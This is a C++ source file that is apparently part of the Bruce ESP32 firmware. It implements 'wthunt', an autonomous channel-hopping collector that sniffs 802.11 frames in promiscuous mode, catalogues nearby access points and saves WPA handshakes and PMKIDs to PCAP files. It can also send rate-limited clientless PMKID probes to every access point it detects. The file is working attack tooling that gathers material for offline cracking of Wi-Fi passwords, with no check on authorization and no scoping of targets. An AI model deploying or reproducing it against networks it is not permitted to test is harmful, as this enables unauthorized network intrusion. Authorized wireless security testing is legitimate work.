// Autonomous channel-hopping PMKID and handshake collector (`wthunt`).
//
// Hops across 2.4 GHz channels 1..13, passively delegates every frame to
// Bruce's existing sniffer() writer (saving to /BrucePCAP/handshakes/), and
// optionally sends rate-limited clientless PMKID probes (max once per BSSID
// per 30s) using fixed-size static tables with zero heap allocation in RX.

#include "wt_hunt.h"
#include "wt_pmkid.h"

#include <LittleFS.h>
#include <SD.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <globals.h>
#include <string.h>

#include "core/display.h"
#include "core/mykeyboard.h"
#include "core/sd_functions.h"
#include "core/wifi/webInterface.h"
#include "core/wifi/wifi_common.h"
#include "modules/wifi/sniffer.h"

void wifi_complete_cleanup(bool wait);
void closeLittleFS();

static constexpr size_t WT_HUNT_MAX_APS = 64;
static constexpr uint32_t WT_HUNT_DWELL_MS = 2500;
static constexpr uint32_t WT_HUNT_PROBE_COOLDOWN_MS = 30000;
static const uint8_t kHuntChannels[13] = {1, 6, 11, 2, 3, 4, 5, 7, 8, 9, 10, 12, 13};

struct WtHuntAp {
    uint8_t bssid[6];
    uint8_t channel;
    char ssid[33];
    uint32_t lastProbeMs;
    bool probed;
    bool used;
};

static WtHuntAp s_huntAps[WT_HUNT_MAX_APS];
static volatile uint32_t s_huntApCount = 0;
static volatile uint32_t s_huntPmkids = 0;
static volatile uint8_t s_huntCurCh = 1;
static volatile bool s_hunting = false;
static portMUX_TYPE s_huntMux = portMUX_INITIALIZER_UNLOCKED;

static uint64_t wtMacKey(const uint8_t mac[6]) {
    uint64_t k = 0;
    for (int i = 0; i < 6; i++) k = (k << 8) | mac[i];
    return k;
}

static void wtExtractSsidStatic(const uint8_t *payload, int len, char out[33]) {
    out[0] = '\0';
    if (!payload || len < 38) return;
    int pos = 36;
    while (pos + 2 <= len) {
        uint8_t tag = payload[pos];
        uint8_t ieLen = payload[pos + 1];
        if (pos + 2 + ieLen > len) break;
        if (tag == 0x00) {
            int n = ieLen > 32 ? 32 : ieLen;
            int w = 0;
            for (int i = 0; i < n; i++) {
                uint8_t c = payload[pos + 2 + i];
                if (c >= 32 && c < 127) out[w++] = (char)c;
            }
            out[w] = '\0';
            return;
        }
        pos += 2 + ieLen;
    }
}

// Runs in the Wi-Fi task: zero heap allocation, then delegates to sniffer().
static void wtHuntRxCallback(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_hunting) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const int len = pkt->rx_ctrl.sig_len;
    if (len >= 24) {
        const uint8_t *frame = pkt->payload;
        uint16_t fc = (uint16_t)frame[0] | ((uint16_t)frame[1] << 8);
        uint8_t ftype = (fc >> 2) & 0x03;
        uint8_t subtype = (fc >> 4) & 0x0F;

        if (ftype == 0 && (subtype == 0x08 || subtype == 0x05) && len >= 38) {
            const uint8_t *bssid = frame + 16;
            if (!(bssid[0] & 0x01)) {
                char ssid[33];
                wtExtractSsidStatic(frame, len, ssid);
                uint8_t curCh = s_huntCurCh;
                portENTER_CRITICAL(&s_huntMux);
                int slot = -1;
                int freeSlot = -1;
                for (size_t i = 0; i < WT_HUNT_MAX_APS; i++) {
                    if (s_huntAps[i].used && memcmp(s_huntAps[i].bssid, bssid, 6) == 0) {
                        slot = (int)i;
                        break;
                    }
                    if (!s_huntAps[i].used && freeSlot < 0) freeSlot = (int)i;
                }
                if (slot < 0 && freeSlot >= 0) {
                    slot = freeSlot;
                    memcpy(s_huntAps[slot].bssid, bssid, 6);
                    s_huntAps[slot].channel = curCh;
                    memcpy(s_huntAps[slot].ssid, ssid, 33);
                    s_huntAps[slot].lastProbeMs = 0;
                    s_huntAps[slot].probed = false;
                    s_huntAps[slot].used = true;
                    s_huntApCount = s_huntApCount + 1;
                } else if (slot >= 0) {
                    s_huntAps[slot].channel = curCh;
                    if (s_huntAps[slot].ssid[0] == '\0' && ssid[0] != '\0') {
                        memcpy(s_huntAps[slot].ssid, ssid, 33);
                    }
                }
                portEXIT_CRITICAL(&s_huntMux);
            }
        } else if (ftype == 2 && wtHasEapolPmkid(frame, len)) {
            s_huntPmkids = s_huntPmkids + 1;
        }
    }
    sniffer(buf, type);
}

static bool wtPollBreakHunt(char *buf, size_t bufSize, size_t &len) {
    while (Serial.available()) {
        char c = (char)Serial.read();
        if (c == '\n' || c == '\r') {
            if (len > 0) {
                buf[len] = '\0';
                bool matched = (strcmp(buf, "brkhunt") == 0);
                len = 0;
                if (matched) return true;
            }
        } else if (len + 1 < bufSize) {
            buf[len++] = c;
        }
    }
    return false;
}

static void wtDrawHuntScreen(uint8_t curCh, uint32_t aps, uint32_t pmkids, int hs, uint32_t remSec) {
    drawMainBorderWithTitle("WiFi Hunt");
    tft.setTextSize(FP);
    tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
    tft.setCursor(8, 34);
    tft.printf("Channel: %u  (%lus left)", curCh, (unsigned long)remSec);
    tft.setCursor(8, 52);
    tft.printf("APs: %lu   PMKID: %lu", (unsigned long)aps, (unsigned long)pmkids);
    tft.setCursor(8, 70);
    tft.printf("Saved HS/PMKID: %d", hs);
    tft.setCursor(8, tftHeight - 14);
    tft.print("Esc / brkhunt to stop");
}

bool wtHuntRun(uint16_t seconds, bool activePmkidProbe) {
    if (seconds < 5) seconds = 5;
    if (seconds > 600) seconds = 600;

    cleanlyStopWebUiForWiFiFeature();
    wifi_complete_cleanup(true);

    FS *fs = nullptr;
    bool sdOk = setupSdCard();
    bool openedLittleFs = false;
    if (sdOk) {
        fs = &SD;
    } else if (setupLittleFS()) {
        fs = &LittleFS;
        openedLittleFs = true;
    } else {
        Serial.println("WT_ERR storage unavailable");
        return false;
    }

    sniffer_wait_for_flush(1500);
    sniffer_reset_handshake_cache();
    registeredBeacons.clear();

    portENTER_CRITICAL(&s_huntMux);
    memset(s_huntAps, 0, sizeof(s_huntAps));
    s_huntApCount = 0;
    s_huntPmkids = 0;
    s_huntCurCh = kHuntChannels[0];
    portEXIT_CRITICAL(&s_huntMux);

    if (!WiFi.mode(WIFI_MODE_APSTA)) {
        Serial.println("WT_ERR wifi mode failed");
        if (openedLittleFs) closeLittleFS();
        return false;
    }
    vTaskDelay(pdMS_TO_TICKS(100));
    wifiAllowFull24GHzBand();
    esp_wifi_set_storage(WIFI_STORAGE_RAM);

    if (!sniffer_prepare_storage(fs, sdOk)) {
        Serial.println("WT_ERR sniffer storage failed");
        wifi_complete_cleanup(true);
        if (openedLittleFs) closeLittleFS();
        return false;
    }
    sniffer_set_mode(SnifferMode::HandshakesOnly);

    const int startHs = num_HS;
    size_t chIdx = 0;
    uint8_t curCh = kHuntChannels[chIdx];
    ch = (curCh >= 1 && curCh <= 12) ? (uint8_t)(curCh - 1) : 11;
    s_huntCurCh = curCh;

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(wtHuntRxCallback);
    esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);
    s_hunting = true;

    unsigned long startMs = millis();
    unsigned long deadline = startMs + (unsigned long)seconds * 1000UL;
    unsigned long chEnteredMs = startMs;
    unsigned long lastReportMs = 0;
    bool probedThisChannel = false;
    bool cancelled = false;
    char brkBuf[24] = {0};
    size_t brkLen = 0;

    while (!cancelled && (long)(millis() - deadline) < 0) {
        if (wtPollBreakHunt(brkBuf, sizeof(brkBuf), brkLen) || check(EscPress)) {
            cancelled = true;
            break;
        }

        unsigned long now = millis();

        // After 500 ms on the channel, send rate-limited PMKID probes to newly seen APs.
        if (activePmkidProbe && !probedThisChannel && (now - chEnteredMs) >= 500UL) {
            probedThisChannel = true;
            struct ProbeTarget {
                uint8_t bssid[6];
                char ssid[33];
            };
            ProbeTarget batch[8];
            size_t batchCount = 0;

            portENTER_CRITICAL(&s_huntMux);
            for (size_t i = 0; i < WT_HUNT_MAX_APS && batchCount < 8; i++) {
                if (!s_huntAps[i].used || s_huntAps[i].channel != curCh) continue;
                if (s_huntAps[i].probed && (now - s_huntAps[i].lastProbeMs) < WT_HUNT_PROBE_COOLDOWN_MS) {
                    continue;
                }
                s_huntAps[i].probed = true;
                s_huntAps[i].lastProbeMs = now;
                memcpy(batch[batchCount].bssid, s_huntAps[i].bssid, 6);
                memcpy(batch[batchCount].ssid, s_huntAps[i].ssid, 33);
                batchCount++;
            }
            portEXIT_CRITICAL(&s_huntMux);

            for (size_t i = 0; i < batchCount; i++) {
                if (wtPollBreakHunt(brkBuf, sizeof(brkBuf), brkLen) || check(EscPress)) {
                    cancelled = true;
                    break;
                }
                if (sniffer_is_handshake_ready(wtMacKey(batch[i].bssid))) continue;
                wtSendPmkidProbe(batch[i].bssid, batch[i].ssid);
                vTaskDelay(pdMS_TO_TICKS(20));
            }
            if (cancelled) break;
        }

        if (lastReportMs == 0 || (now - lastReportMs) >= 2500UL) {
            lastReportMs = now;
            int hsDelta = num_HS - startHs;
            if (hsDelta < 0) hsDelta = 0;
            uint32_t remSec = (deadline > now) ? (uint32_t)((deadline - now) / 1000UL) : 0;
            Serial.printf("WT_HUNT ch=%u aps=%lu pmkid=%lu hs=%d\n", curCh,
                          (unsigned long)s_huntApCount, (unsigned long)s_huntPmkids, hsDelta);
            wtDrawHuntScreen(curCh, s_huntApCount, s_huntPmkids, hsDelta, remSec);
        }

        if ((now - chEnteredMs) >= WT_HUNT_DWELL_MS) {
            chIdx = (chIdx + 1) % (sizeof(kHuntChannels) / sizeof(kHuntChannels[0]));
            curCh = kHuntChannels[chIdx];
            ch = (curCh >= 1 && curCh <= 12) ? (uint8_t)(curCh - 1) : 11;
            s_huntCurCh = curCh;
            esp_wifi_set_channel(curCh, WIFI_SECOND_CHAN_NONE);
            chEnteredMs = now;
            probedThisChannel = false;
        }

        vTaskDelay(pdMS_TO_TICKS(25));
    }

    s_hunting = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    sniffer_wait_for_flush(1000);
    wifi_complete_cleanup(true);
    if (openedLittleFs) closeLittleFS();

    int hsDelta = num_HS - startHs;
    if (hsDelta < 0) hsDelta = 0;
    Serial.printf("WT_HUNT_END aps=%lu hs=%d\n", (unsigned long)s_huntApCount, hsDelta);
    return true;
}
